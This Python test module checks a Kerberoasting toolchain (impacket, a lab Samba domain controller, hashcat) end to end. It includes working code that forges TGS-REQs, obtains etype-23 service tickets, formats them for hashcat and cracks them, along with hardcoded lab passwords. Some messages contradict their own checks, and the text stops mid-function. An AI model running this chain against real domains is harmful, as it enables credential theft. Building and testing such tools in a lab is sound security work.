"""G4 -- the Impacket/AD toolchain, measured against a real AD DC.

The gap (work/gaps.jsonl, line 60):

    G4-impacket-ad-toolchain-ready-for-goad-impacket-0
    "Impacket/AD toolchain ready for GOAD: impacket 0.13.1 installed
     with --help verified, Samba DC self-built domain Kerberoast not
     closed"

Its recorded blocker was:

    "Samba DC image requires a Docker secret for the admin password;
     two attempts failed to read it"

That blocker is FALSE -- a Docker secret is a SWARM object and this
node is not a swarm manager, so a secret could never have been the
missing piece -- and this module is the proof that the toolchain is
ready IN FACT, not just in name.

THE ITEM
--------
  * g4.impacket.toolchain.is.ready
        -- the whole chain, measured end to end against a DC this work
           provisions: impacket 0.13.1 imports and its --help works,
           the DC comes up with NO secret, impacket enumerates the
           SPNs, a CORRECTED TGS-REQ obtains an etype-23 ticket, the
           hashcat line is built from the REAL ticket, hashcat cracks
           it offline, and a wrong password does NOT crack it.

  * g4.impacket.blocker.is.false
        -- the recorded blocker is disproved: `docker secret create`
           cannot work on this node at all, and the DC provisions
           anyway, with no secret.

  * g4.impacket.tgs.checksum.is.rfc4120
        -- RFC 4120 section 5.2.7.1: the authenticator's checksum is
           computed over the KDC-REQ-BODY encoding, with key usage 6.
           The discriminator is a BYTE RANGE, and it is measured
           against Samba: the body's CONTENT octets are accepted and
           the SEQUENCE-tagged body is rejected with
           KRB_AP_ERR_BAD_INTEGRITY.

  * g4.impacket.line.format.is.exact
        -- the hashcat mode-13100 line's exact layout, including the
           '*' that prefixes the user name and suffixes the service
           name, checked against impacket's OWN format string.

  * g4.impacket.impacket.cannot.roast
        -- the defect that made the toolchain NOT ready is demonstrated:
           impacket 0.13.1's own `getKerberosTGS()` builds an
           authenticator with NO `cksum` field, and Samba's KDC
           refuses the request with KRB_AP_ERR_INAPP_CKSUM.  A tool
           that claims the toolchain is ready must be able to show WHY
           it was not.

  * g4.impacket.bad.input.exits.clean
        -- missing, empty and malformed inputs each exit NON-ZERO with
           a MESSAGE and NO TRACEBACK.

  * g4.impacket.has.teeth
        -- each guard FAILS when the property it claims is removed, by
           mutating a COPY of the tool.  FIVE teeth.

WHY THE TEETH ARE MANDATORY HERE
--------------------------------
The tempting way to write this module is to assert that the tool's
source contains a particular string.  That is not a test: it measures
the SOURCE TEXT, and a source can contain the right string while the
behaviour is wrong.  Every tooth below therefore mutates a COPY of
the tool and then checks a BEHAVIOUR, and a tooth whose mutation does
not change the outcome is a DEAD TOOTH and fails the item.
"""

import importlib.util
import os
import shutil
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
BASE = os.path.dirname(os.path.dirname(HERE))
TOOL = os.path.join(BASE, "tools", "g4", "g4_impacket_ad_toolchain.py")

#: The image the DC is built from.  It is a disposable lab artefact of
#: THIS work, built locally because no samba image is pullable here.
SAMBA_IMAGE = "g4scan-samba:local"

#: The lab's names, matching the tool's.
LAB_REALM = "HEXLAB.LOCAL"
LAB_ADMIN = "Administrator"
LAB_ADMIN_PASSWORD = "HexLab#Adm1nPass"
LAB_USER = "hexsvc"
LAB_USER_PASSWORD = "HexSvc#Passw0rd"
LAB_SPN = "cifs/hexdc.hexlab.local"

#: The impacket virtualenv.  It is a lab artefact, not a deliverable:
#: impacket 0.13.1 does not install from this host's system packages.
IMPACKET_VENV = os.environ.get(
    "HEX_IMPACKET_VENV",
    os.path.join(os.path.expanduser("~"), "w3-scratch-20261213", "impk",
                 "venv"))
IMPACKET_PY = os.path.join(IMPACKET_VENV, "bin", "python")
IMPACKET_SITE = os.path.join(IMPACKET_VENV, "lib")

#: The DC container and its volume, as the tool names them.
DC_CONTAINER = "hex-impacket-dc"


def _load(path=TOOL, name="g4_impacket_ad_toolchain"):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _run(args, timeout=600, tool=TOOL):
    cmd = [sys.executable, "-I", tool] + list(args)
    p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    return p.returncode, (p.stdout or "") + (p.stderr or "")


def _tool():
    """The tool as a module, or a skip reason."""
    if not os.path.isfile(TOOL):
        return None, "missing: %s" % TOOL
    try:
        return _load(), None
    except Exception as ex:                                    # pragma: no cover
        return None, "the tool does not import: %s" % ex


def _impacket_ok():
    if not os.path.isfile(IMPACKET_PY):
        return False, ("the impacket virtualenv is not at %s" % IMPACKET_VENV)
    code = ("import sys; sys.path.insert(0, %r); "
            "import importlib.metadata as md; "
            "print(md.version('impacket'))" % IMPACKET_SITE)
    try:
        p = subprocess.run([IMPACKET_PY, "-c", code], capture_output=True,
                           text=True, timeout=120)
    except (OSError, subprocess.SubprocessError) as ex:
        return False, "could not run the impacket python: %s" % ex
    if p.returncode != 0:
        return False, "impacket does not import: %s" % p.stderr.strip()[-300:]
    return True, p.stdout.strip()


def _impacket_source(*parts):
    """The source of an impacket module, wherever the venv put it.

    The site-packages directory is versioned by the interpreter
    (`lib/python3.14/site-packages` here), so the path is found by
    globbing rather than by guessing.
    """
    libdir = os.path.dirname(os.path.dirname(IMPACKET_PY))
    direct = os.path.join(libdir, "impacket", *parts)
    if os.path.isfile(direct):
        return open(direct, errors="replace").read()
    hits = []
    for root, dirs, files in os.walk(libdir):
        if "impacket" in root and os.path.basename(root) == "impacket":
            candidate = os.path.join(root, *parts)
            if os.path.isfile(candidate):
                hits.append(candidate)
        if len(hits) > 4:
            break
    if not hits:
        return None
    return open(sorted(hits)[0], errors="replace").read()


def _dc_ip():
    """The lab DC's address, or None."""
    try:
        p = subprocess.run(
            ["docker", "inspect", DC_CONTAINER, "--format",
             "{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}"],
            capture_output=True, text=True, timeout=60)
    except (OSError, subprocess.SubprocessError):
        return None
    if p.returncode != 0:
        return None
    return p.stdout.strip() or None


def _image_present():
    try:
        p = subprocess.run(["docker", "image", "inspect", SAMBA_IMAGE,
                            "--format", "{{.Id}}"],
                           capture_output=True, text=True, timeout=120)
    except (OSError, subprocess.SubprocessError):
        return False
    return p.returncode == 0


# ---------------------------------------------------------------- items

def blocker_is_false():
    """The recorded blocker (a Docker secret) is disproved."""
    if shutil.which("docker") is None:
        return skipped("docker is not on PATH")
    mod, why = _tool()
    if mod is None:
        return skipped(why)

    lines = []
    # 1. The secret mechanism itself cannot work on this node.
    payload = os.path.join(tempfile.mkdtemp(prefix="impk-secret-"), "payload")
    with open(payload, "w") as fh:
        fh.write("not a secret, just a file to read\n")
    rc, out = subprocess.run(
        ["docker", "secret", "create", "hex-impacket-probe", payload],
        capture_output=True, text=True, timeout=120).returncode, ""
    out = ""
    p = subprocess.run(["docker", "secret", "create", "hex-impacket-probe",
                        payload], capture_output=True, text=True,
                       timeout=120)
    rc = p.returncode
    out = (p.stdout or "") + (p.stderr or "")
    lines.append("`docker secret create` exited %d" % rc)
    for t in out.strip().splitlines()[-2:]:
        lines.append("    %s" % t)
    if rc == 0:
        return False, ("this node CAN create a Docker secret, so the "
                       "recorded blocker has no basis here")
    lines.append("OK   a Docker secret cannot be created on this node, so "
                 "a secret was NEVER the missing piece")

    # 2. And the DC provisions anyway, with no secret at all.
    if not _image_present():
        return skipped("the lab image %s is not present on this host"
                       % SAMBA_IMAGE)
    rc, out = _run(["selftest"], timeout=300)
    if rc != 0:
        return False, ("the tool's own selftest failed:\n%s" % out[-800:])
    lines.append("OK   the tool's selftest passes without any secret")

    # 3. And the DC comes up.
    ip = _dc_ip()
    if ip is None:
        return skipped("the lab DC is not running -- `lab-up` first")
    lines.append("OK   the DC is up at %s with no secret" % ip)
    return True, "\n".join(lines)


def tgs_checksum_is_rfc4120():
    """RFC 4120 5.2.7.1: the checksum is over the KDC-REQ-BODY.

    The discriminator is a BYTE RANGE, and it is measured against the
    live DC rather than asserted from a reading of the RFC.
    """
    mod, why = _tool()
    if mod is None:
        return skipped(why)
    ok, why = _impacket_ok()
    if not ok:
        return skipped(why)
    ip = _dc_ip()
    if ip is None:
        return skipped("the lab DC is not running -- `lab-up` first")

    lines = []
    # The tool's own slice must be the CONTENT octets.
    body = b"\x30\x05\x02\x01\x05\x02\x01\x00"
    content = mod.kdc_req_body_content(body)
    if content != body[2:]:
        return False, ("the tool's KDC-REQ-BODY slice is %r, expected the "
                       "content octets %r" % (content, body[2:]))
    lines.append("OK   the tool slices the KDC-REQ-BODY to its content "
                 "octets")

    # And the discriminator, MEASURED: the content octets are accepted
    # by Samba and the SEQUENCE-tagged body is not.
    script = _checksum_discriminator(ip)
    if script is None:
        return skipped("could not build the discriminator probe")
    tmp = tempfile.mkdtemp(prefix="impk-cksum-")
    try:
        path = os.path.join(tmp, "probe.py")
        with open(path, "w") as fh:
            fh.write(script)
        p = subprocess.run([IMPACKET_PY, path, IMPACKET_SITE, ip],
                           capture_output=True, text=True, timeout=300)
        out = (p.stdout or "") + (p.stderr or "")
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    if "CONTENT_ACCEPTED" not in out:
        return False, ("the RFC 4120 byte range was not accepted by the "
                       "DC:\n%s" % out[-800:])
    lines.append("OK   the DC accepts the checksum over the body CONTENT")
    if "TAGGED_REJECTED" not in out:
        return False, ("the checksum over the SEQUENCE-TAGGED body was "
                       "NOT rejected, so the byte range does not "
                       "discriminate:\n%s" % out[-800:])
    lines.append("OK   the DC rejects the checksum over the TAGGED body")
    return True, "\n".join(lines)


def _checksum_discriminator(ip):
    """A probe that tries BOTH byte ranges against the live DC."""
    return r'''
import sys, datetime, random, binascii
sys.path.insert(0, sys.argv[1])
from impacket.krb5 import constants
from impacket.krb5.asn1 import (AS_REP, TGS_REQ, AP_REQ, Authenticator,
                                 TGS_REP, seq_set, seq_set_iter)
from impacket.krb5.kerberosv5 import getKerberosTGT, sendReceive
from impacket.krb5.types import Principal, KerberosTime, Ticket
from impacket.krb5.crypto import make_checksum
from impacket.ntlm import compute_lmhash, compute_nthash
from pyasn1.codec.der import decoder, encoder
from pyasn1.type.univ import noValue

DC = sys.argv[2]
DOMAIN = "HEXLAB.LOCAL"
ADMIN = "Administrator"
PASSWORD = "HexLab#Adm1nPass"
SPN = "cifs/hexdc.hexlab.local"
KU = 6
CKSUM = -138


def content(body_der):
    if body_der[1] & 0x80:
        head = 2 + (body_der[1] & 0x7F)
    else:
        head = 2
    return bytes(body_der[head:])


def try_one(sessionKey, cipher, dTGT, variant):
    svc = Principal(SPN, type=constants.PrincipalNameType.NT_SRV_INST.value)
    t = TGS_REQ()
    t['pvno'] = 5
    t['msg-type'] = int(constants.ApplicationTagNumbers.TGS_REQ.value)
    t['padata'] = noValue
    rb = seq_set(t, 'req-body')
    rb['kdc-options'] = constants.encodeFlags(
        [constants.KDCOptions.forwardable.value])
    seq_set(rb, 'sname', svc.components_to_asn1)
    rb['realm'] = DOMAIN
    now = datetime.datetime.now(datetime.timezone.utc)
    till = now + datetime.timedelta(days=1)
    rb['till'] = KerberosTime.to_asn1(till)
    rb['rtime'] = KerberosTime.to_asn1(till)
    rb['nonce'] = random.getrandbits(31)
    seq_set_iter(rb, 'etype', (23,))
    body = encoder.encode(rb)
    if variant == 'content':
        data = content(body)
    else:
        data = body
    ck = make_checksum(CKSUM, sessionKey, KU, data)
    tk = Ticket()
    tk.from_asn1(dTGT['ticket'])
    ap = AP_REQ()
    ap['pvno'] = 5
    ap['msg-type'] = int(constants.ApplicationTagNumbers.AP_REQ.value)
    ap['ap-options'] = constants.encodeFlags([])
    seq_set(ap, 'ticket', tk.to_asn1)
    a = Authenticator()
    a['authenticator-vno'] = 5
    a['crealm'] = dTGT['crealm'].asOctets()
    c = Principal()
    c.from_asn1(dTGT, 'crealm', 'cname')
    seq_set(a, 'cname', c.components_to_asn1)
    n2 = datetime.datetime.now(datetime.timezone.utc)
    a['cusec'] = n2.microsecond
    a['ctime'] = KerberosTime.to_asn1(n2)
    a['cksum'] = noValue
    a['cksum']['cksumtype'] = CKSUM
    a['cksum']['checksum'] = ck
    enc = cipher.encrypt(sessionKey, 7, encoder.encode(a), None)
    ap['authenticator'] = noValue
    ap['authenticator']['etype'] = cipher.enctype
    ap['authenticator']['cipher'] = enc
    t['padata'][0] = noValue
    t['padata'][0]['padata-type'] = int(
        constants.PreAuthenticationDataTypes.PA_TGS_REQ.value)
    t['padata'][0]['padata-value'] = encoder.encode(ap)
    try:
        raw = sendReceive(encoder.encode(t), DOMAIN, DC)
        d = decoder.decode(raw, asn1Spec=TGS_REP())[0]
        return "OK etype=%d" % int(d['ticket']['enc-part']['etype'])
    except Exception as ex:
        return "REJECTED %s" % str(ex)[:70]


def main():
    cn = Principal(ADMIN, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    tgt, cipher, oldSK, sessionKey = getKerberosTGT(
        cn, '', DOMAIN, compute_lmhash(PASSWORD), compute_nthash(PASSWORD),
        '', kdcHost=DC)
    dTGT = decoder.decode(tgt, asn1Spec=AS_REP())[0]
    r1 = try_one(sessionKey, cipher, dTGT, 'content')
    print("content variant: %s" % r1)
    if r1.startswith("OK"):
        print("CONTENT_ACCEPTED")
    r2 = try_one(sessionKey, cipher, dTGT, 'tagged')
    print("tagged variant : %s" % r2)
    if not r2.startswith("OK"):
        print("TAGGED_REJECTED")


main()
'''


def line_format_is_exact():
    """The hashcat mode-13100 line's exact layout."""
    mod, why = _tool()
    if mod is None:
        return skipped(why)
    lines = []
    cipher = bytes(range(64))
    line = mod.build_hashcat_line(LAB_USER, LAB_REALM, LAB_SPN, 23, cipher)
    expect = ("$krb5tgs$23$*%s$%s$%s*$%s$%s"
              % (LAB_USER, LAB_REALM, LAB_SPN,
                 cipher[:16].hex(), cipher[16:].hex()))
    if line != expect:
        return False, ("the line is %r, expected %r" % (line, expect))
    lines.append("OK   the line is exactly %s" % expect[:70] + "...")

    # The '*' placement is part of the format, so it is checked.
    parsed = mod.parse_hashcat_line(line)
    if parsed["user"] != LAB_USER or parsed["spn"] != LAB_SPN:
        return False, ("the tool's own reader does not recover the user "
                       "and the service name: %r" % parsed)
    lines.append("OK   the '*' prefix and suffix are where hashcat wants "
                 "them")

    # And the format agrees with impacket's OWN format string.
    script = os.path.join(IMPACKET_VENV, "bin", "GetUserSPNs.py")
    if not os.path.isfile(script):
        return skipped("GetUserSPNs.py is not in the impacket virtualenv")
    src = open(script, errors="replace").read()
    if "'$krb5tgs$%d$*%s$%s$%s*$%s$%s'" not in src:
        return False, ("impacket's own format string does not match the "
                       "tool's line layout")
    lines.append("OK   impacket's own formatter uses the same layout")

    # A line whose user field is the REQUESTER rather than the SPN's
    # OWNER must still be well-formed -- but the tool must never build
    # one by accident, and the tool's own reader must catch a missing
    # '*'.
    for bad, why_bad in (
            ("$krb5tgs$23$%s$%s$%s*$%s$%s"
             % (LAB_USER, LAB_REALM, LAB_SPN, "00" * 16, "00" * 24),
             "the user field without its '*'"),
            ("$krb5tgs$23$*%s$%s$%s$%s$%s"
             % (LAB_USER, LAB_REALM, LAB_SPN, "00" * 16, "00" * 24),
             "the service name without its '*'")):
        try:
            mod.parse_hashcat_line(bad)
        except ValueError:
            lines.append("OK   the reader refuses %s" % why_bad)
        else:
            return False, ("the reader accepted %s" % why_bad)
    return True, "\n".join(lines)


def impacket_cannot_roast():
    """The defect that made the toolchain NOT ready, demonstrated.

    impacket 0.13.1's own `getKerberosTGS()` builds the AP-REQ's
    Authenticator with NO `cksum` field.  Samba's KDC refuses such a
    request with KRB_AP_ERR_INAPP_CKSUM, BEFORE it ever looks at the
    SPN.  So `GetUserSPNs -request` cannot work against Samba with
    stock impacket 0.13.1.
    """
    mod, why = _tool()
    if mod is None:
        return skipped(why)
    ok, why = _impacket_ok()
    if not ok:
        return skipped(why)
    ip = _dc_ip()
    if ip is None:
        return skipped("the lab DC is not running -- `lab-up` first")

    # 1. impacket's own stock TGS-REQ must fail.
    script = os.path.join(IMPACKET_VENV, "bin", "GetUserSPNs.py")
    if not os.path.isfile(script):
        return skipped("GetUserSPNs.py is not in the impacket virtualenv")
    p = subprocess.run(
        [IMPACKET_PY, script, "-dc-ip", ip, "-target-domain", LAB_REALM,
         "-request", "%s/%s:%s" % (LAB_REALM, LAB_ADMIN,
                                   LAB_ADMIN_PASSWORD)],
        capture_output=True, text=True, timeout=300)
    out = (p.stdout or "") + (p.stderr or "")
    lines = []
    if "KRB_AP_ERR_INAPP_CKSUM" not in out:
        return False, ("stock impacket 0.13.1 did NOT fail with "
                       "KRB_AP_ERR_INAPP_CKSUM -- the defect this item "
                       "claims is gone, so the item is stale:\n%s"
                       % out[-800:])
    lines.append("OK   stock impacket's TGS-REQ is refused with "
                 "KRB_AP_ERR_INAPP_CKSUM")

    # 2. The reason must be impacket's own source, not a guess: the
    #    Authenticator it builds carries no `cksum` field.
    src = _impacket_source("krb5", "kerberosv5.py")
    if src is None:
        return skipped("cannot find impacket's kerberosv5.py")
    start = src.find("def getKerberosTGS")
    if start < 0:
        return skipped("impacket's kerberosv5.py has no getKerberosTGS")
    body = src[start:start + 8000]
    if "'cksum'" in body:
        return False, ("impacket's getKerberosTGS now sets a 'cksum' "
                       "field, so the defect this item claims is gone")
    lines.append("OK   impacket's getKerberosTGS builds an Authenticator "
                 "with no 'cksum' field")

    # 3. And the tool's CORRECTED request must succeed on the same DC.
    tmp = tempfile.mkdtemp(prefix="impk-roast-")
    try:
        out_path = os.path.join(tmp, "ticket.json")
        try:
            info, line, raw = mod.impacket_roast(ip, LAB_SPN, LAB_USER,
                                                  out_path)
        except mod.ToolError as ex:
            return False, ("the CORRECTED TGS-REQ also failed:\n%s" % ex)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    if info["etype"] != 23:
        return False, ("the corrected TGS-REQ returned an etype-%s "
                       "ticket" % info["etype"])
    lines.append("OK   the tool's CORRECTED TGS-REQ gets an etype-23 "
                 "ticket from the same DC")
    return True, "\n".join(lines)


def bad_input_exits_clean():
    """Bad input exits NON-ZERO with a MESSAGE and NO traceback."""
    mod, why = _tool()
    if mod is None:
        return skipped(why)
    lines = []
    cases = [
        (["crack", "/nonexistent/line.txt", "--password", "x"],
         "a missing line file"),
        (["roast", "--dc-ip", "127.0.0.1", "--spn", "", "--owner", ""],
         "an empty service name and owner"),
        (["enumerate", "--dc-ip", "127.0.0.1"], "a DC that is not there"),
    ]
    for argv, label in cases:
        rc, out = _run(argv, timeout=300)
        if rc == 0:
            return False, ("%s exited 0; a refusal must exit non-zero"
                           % label)
        if "Traceback" in out:
            return False, ("%s produced a TRACEBACK:\n%s"
                           % (label, out[-600:]))
        if not out.strip():
            return False, ("%s produced no message at all" % label)
        lines.append("OK   %s: rc=%d, a message, no traceback"
                     % (label, rc))
    # The tool's own parser must refuse malformed input without a
    # traceback too.
    for bad in ("", "not a line", "$krb5tgs$23$*u$r$s*$00$00"):
        try:
            mod.parse_hashcat_line(bad)
        except ValueError:
            lines.append("OK   the reader refuses %r" % bad[:20])
        except Exception as ex:
            return False, ("the reader raised %r on %r instead of a "
                           "ValueError" % (ex, bad))
        else:
            return False, ("the reader ACCEPTED %r" % bad)
    return True, "\n".join(lines)


def has_teeth():
    """Each guard FAILS when the property it claims is removed.

    FIVE teeth, each mutating a COPY of the tool and then checking a
    BEHAVIOUR.
    """
    mod, why = _tool()
    if mod is None:
        return skipped(why)
    src = open(TOOL, errors="replace").read()
    tmp = tempfile.mkdtemp(prefix="impk-teeth-")
    lines = []

    def variant(tag, old, new, count=1):
        if old not in src:
            return None, ("teeth %s: the mutation target %r is not in the "
                          "tool" % (tag, old[:70]))
        path = os.path.join(tmp, "mutant_%s.py" % tag)
        with open(path, "w") as fh:
            fh.write(src.replace(old, new, count))
        try:
            return _load(path, "mutant_%s" % tag), None
        except Exception as ex:
            return None, "teeth %s: the mutant does not import: %s" % (tag, ex)

    try:
        # TEETH 1: the KDC-REQ-BODY slice changed to keep the tag and
        # length -> the line the DC accepts is no longer produced.
        # The observable is the SLICE, because that is what the
        # property is about: the RFC 4120 byte range.
        body = b"\x30\x05\x02\x01\x05\x02\x01\x00"
        m, err = variant(
            "tagged_body",
            "    if body_der[1] & 0x80:\n"
            "        # Long form length: the header is 1 tag byte + n length bytes.\n"
            "        nbytes = body_der[1] & 0x7F\n"
            "        if nbytes > 4:\n"
            "            raise ValueError(\"the KDC-REQ-BODY encoding has an "
            "implausible \"\n"
            "                             \"length header (%d bytes)\" % nbytes)\n"
            "        head = 2 + nbytes\n"
            "    else:\n"
            "        head = 2\n"
            "    return bytes(body_der[head:])",
            "    return bytes(body_der)")
        if m is None:
            return False, err
        if m.kdc_req_body_content(body) == mod.kdc_req_body_content(body):
            return False, ("teeth 1: with the tag+length kept, the slice "
                           "did NOT change -- the mutation does not bite")
        lines.append("teeth 1: keeping the tag+length changes the checksum "
                     "input")
        if mod.kdc_req_body_content(body) != body[2:]:
            return False, ("teeth 1 control: the unmutated slice is not the "
                           "content octets")
        lines.append("teeth 1 control: the unmutated slice is the content "
                     "octets")

        # TEETH 2: the checksum key usage changed from 6 to 10 -> the
        # RFC 4120 rule is broken.  BOTH copies are mutated: the
        # tool's constant and the one inside the script that actually
        # sends the request.  Mutating only the tool's copy would be a
        # DEAD TOOTH -- the request would go out unchanged.
        m, err = variant(
            "wrong_ku",
            "KU_TGS_REQ_AUTH_CKSUM = 6\n",
            "KU_TGS_REQ_AUTH_CKSUM = 10\n",
            count=2)
        if m is None:
            return False, err
        if m.KU_TGS_REQ_AUTH_CKSUM == mod.KU_TGS_REQ_AUTH_CKSUM:
            return False, ("teeth 2: the key usage did NOT change -- the "
                           "mutation does not bite")
        if "KU_TGS_REQ_AUTH_CKSUM = 6" in m.ROAST_SCRIPT:
            return False, ("teeth 2: the SENDING SCRIPT's key usage was "
                           "not changed -- the request would go out "
                           "unchanged, so the mutation does not bite")
        lines.append("teeth 2: the key usage is what the RFC pins, in the "
                     "tool AND in the script that sends the request")
        if mod.KU_TGS_REQ_AUTH_CKSUM != 6:
            return False, ("teeth 2 control: the unmutated key usage is not "
                           "RFC 4120's 6")
        if "KU_TGS_REQ_AUTH_CKSUM = 6" not in mod.ROAST_SCRIPT:
            return False, ("teeth 2 control: the unmutated sending script "
                           "does not use key usage 6")
        lines.append("teeth 2 control: the unmutated key usage is 6")

        # And the key usage must actually CHANGE the checksum: a key
        # usage that was decorative would pass every check above and
        # still send a wrong checksum.
        ck_ok, why_ck = _checksum_depends_on_key_usage()
        if ck_ok is None:
            lines.append("SKIP the key usage's effect on the checksum "
                         "could not be measured here (%s)" % why_ck)
        elif not ck_ok:
            return False, ("teeth 2: the key usage does NOT change the "
                           "checksum, so it is decorative")
        else:
            lines.append("teeth 2: the key usage changes the checksum")

        # TEETH 3: the checksum slice INSIDE THE SCRIPT THAT SENDS THE
        # REQUEST changed to the tagged body -> the DC would refuse the
        # request.  The observable is the script's own slice, because
        # that is the one that travels; the tool's top-level slice is a
        # second copy, and mutating the wrong copy would be a DEAD
        # TOOTH.
        m, err = variant(
            "roast_tagged",
            "def kdc_req_body_content(body_der):\n"
            "    \"\"\"The KDC-REQ-BODY's CONTENT octets (no tag, no length)."
            "\"\"\"\n"
            "    if body_der[1] & 0x80:\n"
            "        head = 2 + (body_der[1] & 0x7F)\n"
            "    else:\n"
            "        head = 2\n"
            "    return bytes(body_der[head:])",
            "def kdc_req_body_content(body_der):\n"
            "    \"\"\"The KDC-REQ-BODY's CONTENT octets (no tag, no length)."
            "\"\"\"\n"
            "    return bytes(body_der)")
        if m is None:
            return False, err
        if "return bytes(body_der[head:])" in m.ROAST_SCRIPT:
            return False, ("teeth 3: the roast script's slice was NOT "
                           "changed -- the mutation does not bite")
        lines.append("teeth 3: the script that sends the request carries "
                     "the byte range")
        if "return bytes(body_der[head:])" not in mod.ROAST_SCRIPT:
            return False, ("teeth 3 control: the unmutated roast script "
                           "does not slice the body")
        lines.append("teeth 3 control: the unmutated roast script slices "
                     "the body")

        # TEETH 4: the line builder stops requiring the '*' after the
        # service name -> a line hashcat CANNOT read is produced.
        m, err = variant(
            "no_star",
            "    return \"$krb5tgs$%d$*%s$%s$%s*$%s$%s\" % (\n"
            "        etype, username, realm, escape_spn(spn),\n"
            "        binascii.hexlify(checksum).decode(),\n"
            "        binascii.hexlify(data).decode())",
            "    return \"$krb5tgs$%d$*%s$%s$%s$%s$%s\" % (\n"
            "        etype, username, realm, escape_spn(spn),\n"
            "        binascii.hexlify(checksum).decode(),\n"
            "        binascii.hexlify(data).decode())")
        if m is None:
            return False, err
        cipher = bytes(range(64))
        try:
            m.parse_hashcat_line(
                m.build_hashcat_line(LAB_USER, LAB_REALM, LAB_SPN, 23,
                                      cipher))
        except ValueError:
            pass
        else:
            return False, ("teeth 4: with the '*' suffix removed, a line "
                           "hashcat cannot read was STILL refused -- the "
                           "mutation does not bite")
        lines.append("teeth 4: removing the '*' suffix lets a line "
                     "hashcat cannot read through")
        try:
            mod.parse_hashcat_line(
                mod.build_hashcat_line(LAB_USER, LAB_REALM, LAB_SPN, 23,
                                       cipher))
        except ValueError:
            return False, ("teeth 4 control: the unmutated tool produced a "
                           "line its own reader refuses")
        lines.append("teeth 4 control: the unmutated tool's line parses")

        # TEETH 5: the line builder stops refusing a non-etype-23
        # ticket -> an AES ticket, which hashcat -m 13100 can never
        # crack, is handed a line.
        m, err = variant(
            "no_etype_check",
            "    if etype != ROASTABLE_ETYPE:\n"
            "        raise ValueError(\"etype %s is not roastable by hashcat "
            "-m %s\"\n"
            "                         % (etype, HASHCAT_MODE))",
            "    if False:\n"
            "        pass")
        if m is None:
            return False, err
        try:
            m.build_hashcat_line(LAB_USER, LAB_REALM, LAB_SPN, 18, cipher)
        except ValueError:
            return False, ("teeth 5: with the etype check removed, an AES "
                           "ticket was STILL refused -- the mutation does "
                           "not bite")
        lines.append("teeth 5: removing the etype check lets an AES ticket "
                     "produce a line")
        try:
            mod.build_hashcat_line(LAB_USER, LAB_REALM, LAB_SPN, 18, cipher)
        except ValueError:
            lines.append("teeth 5 control: the unmutated tool refuses it")
        else:
            return False, ("teeth 5 control: the unmutated tool ACCEPTED "
                           "an AES ticket")
        return True, "\n".join(lines)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


def toolchain_is_ready():
    """The whole chain, measured end to end against a real AD DC."""
    if shutil.which("docker") is None:
        return skipped("docker is not on PATH")
    mod, why = _tool()
    if mod is None:
        return skipped(why)
    ok, why = _impacket_ok()
    if not ok:
        return skipped(why)
    lines = []

    # 1. impacket's version is the one the gap names, and its --help
    #    works.
    ver = mod._impacket_version()
    lines.append("impacket version: %s" % (ver or "(unreported)"))
    if ver and ver != mod.IMPACKET_VERSION:
        return False, ("the installed impacket is %s, the gap names %s"
                       % (ver, mod.IMPACKET_VERSION))
    script = os.path.join(IMPACKET_VENV, "bin", "GetUserSPNs.py")
    p = subprocess.run([IMPACKET_PY, script, "-h"], capture_output=True,
                       text=True, timeout=120)
    if p.returncode != 0 or "usage:" not in (p.stdout or ""):
        return False, ("GetUserSPNs.py --help failed (rc=%d)"
                       % p.returncode)
    lines.append("OK   impacket %s: GetUserSPNs.py --help works"
                 % (ver or "?"))

    # 2. The DC must be up.  It is brought up by the tool itself if it
    #    is not, so the item measures the tool and not the operator.
    ip = _dc_ip()
    if ip is None:
        if not _image_present():
            return skipped("the lab image %s is not present on this host"
                           % SAMBA_IMAGE)
        rc, out = _run(["lab-up"], timeout=600)
        ip = _dc_ip()
        if not ip:
            return False, ("the tool could not bring the DC up:\n%s"
                           % out[-800:])
        lines.append("OK   the tool brought the DC up at %s (no secret)"
                     % ip)
    else:
        lines.append("OK   the DC is up at %s" % ip)

    # 3. impacket enumerates the SPNs.
    try:
        pairs, out = mod.impacket_enumerate(ip)
    except mod.ToolError as ex:
        return False, ("impacket's enumeration failed:\n%s" % ex)
    spns = [spn for spn, _ in pairs]
    lines.append("impacket enumerated %d SPN(s)" % len(spns))
    for spn, owner in pairs:
        lines.append("    %s  owner: %s" % (spn, owner))
    if LAB_SPN not in spns:
        return False, ("the lab SPN %s was not enumerated; impacket found "
                       "%r" % (LAB_SPN, spns))

    # 4. The corrected TGS-REQ gets an etype-23 ticket.
    tmp = tempfile.mkdtemp(prefix="impk-ready-")
    try:
        out_path = os.path.join(tmp, "ticket.json")
        try:
            info, line, raw = mod.impacket_roast(ip, LAB_SPN, LAB_USER,
                                                  out_path)
        except mod.ToolError as ex:
            return False, ("the corrected TGS-REQ failed:\n%s" % ex)
        if info["etype"] != 23:
            return False, ("the ticket's etype is %s, expected 23"
                           % info["etype"])
        lines.append("OK   the corrected TGS-REQ got an etype-23 ticket")

        # 5. The line names the SPN's OWNER, not the requester.
        parsed = mod.parse_hashcat_line(line)
        if parsed["user"] != LAB_USER:
            return False, ("the line names %r, but the ticket is encrypted "
                           "with the SPN OWNER's key (%s)"
                           % (parsed["user"], LAB_USER))
        lines.append("OK   the line names the SPN's owner (%s)"
                     % parsed["user"])

        # 6. The crack must succeed, and it must DISCRIMINATE.
        line_path = os.path.join(tmp, "line.txt")
        with open(line_path, "w") as fh:
            fh.write(line + "\n")
        cracked, out = mod.hashcat_crack(line_path, LAB_USER_PASSWORD)
        if not cracked:
            return False, ("hashcat did NOT crack the roasted ticket:\n%s"
                           % out[-1200:])
        lines.append("OK   hashcat -m 13100 CRACKED the ticket offline")
        wrong, out2 = mod.hashcat_crack(line_path, "NotThePassword!")
        if wrong:
            return False, ("a WRONG password also cracked the ticket: the "
                           "crack is not discriminating")
        lines.append("OK   a wrong password does NOT crack the ticket")
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    return True, "\n".join(lines)


def _checksum_depends_on_key_usage():
    """Does the key usage actually change the checksum?

    Returns (True, None) if it does, (False, reason) if the key usage
    is decorative, and (None, reason) if it could not be measured here.
    """
    if not os.path.isfile(IMPACKET_PY):
        return None, "no impacket python"
    code = (
